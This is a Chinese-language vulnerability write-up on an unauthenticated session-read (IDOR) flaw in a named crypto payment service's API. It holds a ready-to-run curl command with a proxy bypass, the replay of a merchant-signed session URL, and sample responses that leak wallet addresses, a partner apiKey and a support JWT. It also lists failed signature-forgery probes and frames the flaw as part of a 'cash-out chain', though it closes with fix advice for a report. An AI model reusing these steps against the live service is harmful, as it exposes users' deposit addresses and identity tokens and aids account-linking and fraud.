# Swapped Connect `GET /api/sessions/{sessionId}` 未授权读取（IDOR）

## 结论

`connect-api.swapped.com` 的会话读取接口只按 `sessionId` 主键取对象，**不校验调用方身份、不要求业务 token/cookie**。
任何人拿到一个 session UUID，就能读到该会话的全链充值地址、商户侧内部用户 ID、合作方 apiKey 和 user_intercom_jwt。

sessionId 为 UUIDv4 不可枚举，但会出现在 `https://connect.swapped.com/?sessionId=<uuid>` 的 iframe 地址中，
可通过 Referer 头、前端日志/埋点、客服截图、浏览器历史外泄。因此该缺陷的实际风险是「一次 UUID 泄露 = 永久可离线读取受害者充值地址与内部 ID」。

价值定位（出金链路）：返回的 `apiKey` + `externalCustomerId` 是商户侧身份的锚点，
可用来说明「该充值地址属于哪个平台用户」，并为后续 merchant 侧接口探测提供面。

## 前置条件

1. 一个 session UUID。合法获得方式：用商户自己的签名 URL 调 `POST /api/sessions`（见步骤 1）。
2. 请求头带浏览器 UA + `Origin`/`Referer: https://connect.swapped.com`。
3. `connect-api.swapped.com/api/*` 不受 Cloudflare 挑战拦截；本机若有系统代理，必须绕过
   （Python `requests.Session().trust_env = False`，curl `--noproxy '*'`）。

## 步骤 1：取得一个合法 sessionId（商户签名创建）

```http
POST https://connect-api.swapped.com/api/sessions?apiKey=<PARTNER_APIKEY>&walletAddress=<0x...>&externalCustomerId=<商户侧用户ID>&name=<Brand>&logo=<url>&signature=<urlencode(base64 HMAC-SHA256)>
User-Agent: <Chrome/130 UA>
Origin: https://connect.swapped.com
Referer: https://connect.swapped.com/
```

```json
HTTP 201
{"sessionId":"<UUID>","...":"..."}
```

签名是 32 字节 base64 的 HMAC-SHA256 族，确定性、无 nonce、覆盖 walletAddress，密钥非公开 apiKey
（差分实测见同库条目：qzino.ai deposit.getSwappedConnectUrl 的 Swapped iframe 签名分析）。
实操上不必逆向：直接用商户页面上拿到的现成签名 URL 重放即可。

## 步骤 2：零凭据读取会话对象

```bash
curl -sS --noproxy '*' \
  -H 'User-Agent: Mozilla/5.0 ... Chrome/130.0.0.0 Safari/537.36' \
  -H 'Accept: application/json, text/plain, */*' \
  -H 'Origin: https://connect.swapped.com' \
  -H 'Referer: https://connect.swapped.com/' \
  'https://connect-api.swapped.com/api/sessions/<UUID>' \
  -w '\nHTTP %{http_code}\n'
```

期望回显（字段已脱敏，地址保留形态）：

```json
HTTP 200
{
  "session": {
    "id": "<UUID>",
    "status": "initiated",
    "wallets": [
      {"coin": "BTC",  "address": "bc1qkdr...q53qgv4"},
      {"coin": "ETH",  "address": "0x6d2a0c...bd4151"},
      {"coin": "USDT", "address": "..."},
      {"coin": "TRX",  "address": "..."},
      {"coin": "SOL",  "address": "..."}
    ],
    "settings": {
      "externalCustomerId": "<商户侧用户 _id>",
      "name": "<Brand>"
    },
    "apiKey": "<PARTNER_APIKEY redacted>"
  },
  "user_intercom_jwt": "<JWT redacted>"
}
```

要点：
- 请求里**没有任何** Authorization / Cookie 业务会话；只带 CF 边缘 cookie 就通过。
- `user_intercom_jwt` 是客服侧身份令牌，有效期约 1 小时。
- `externalCustomerId` 是商户（本例为 qzino Mongo）的用户 _id，可把「充值地址 ↔ 平台账号」绑死。

## 判据

- 200 + `session.wallets[]` 多链地址 + `settings.externalCustomerId` → 越权成立。
- 对照组：`GET /api/sessions?apiKey=<PARTNER_APIKEY>` → **404**（`Cannot GET /api/sessions`），
  证明没有会话列表接口，泄露面限于已知 UUID，不能批量枚举。

## 附：同域其它面顺手探过（未成功，别再重复走）

在 `widget.swapped.com` / `connect-api.swapped.com` 试过 merchant 交易读取接口的几种错误签名用法，均不可用：

```text
POST https://widget.swapped.com/api/v1/merchant/get_transactions
  变体：无签名 / sig=HMAC(body, apiKey)（把公开 apiKey 当密钥）/ sig=HMAC(body,'') / 复用 iframe 签名
GET  .../merchant/get_transactions?apiKey=<key>
GET  https://connect-api.swapped.com/api/sessions/<UUID>/orders
GET  https://connect-api.swapped.com/api/sessions/<UUID>/refresh
GET  https://connect-api.swapped.com/api/session-status?sessionId=<UUID>
POST https://connect-api.swapped.com/api/sessions/refresh/<UUID>
```

结论：公开 apiKey 不能直接读商户交易流水，签名密钥是私有的；`/orders`、`/refresh`、`session-status` 均无未授权读面。
出金链路的资金动作未通过本条打通（本条只到「读会话/读地址/读标识」）。

## 修复建议（面向报告）

按登录主体校验 session 归属；会话读取改用一次性短令牌而非纯 UUID 主键；
不要把 partner apiKey 与 user_intercom_jwt 放进对客户端可见的会话对象。
